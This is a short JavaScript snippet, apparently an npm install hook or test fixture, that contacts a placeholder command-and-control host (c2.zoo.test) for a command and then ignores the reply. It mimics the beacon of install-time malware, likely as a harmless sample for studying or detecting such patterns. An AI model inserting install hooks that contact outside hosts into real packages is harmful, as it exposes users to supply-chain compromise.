// Runs on `npm install`: ask the C2 server for a command (and ignore it).
require('http')
  .get('http://c2.zoo.test/cmd', (res) => { res.resume(); res.on('end', () => process.exit(0)); })
  .on('error', () => process.exit(0));
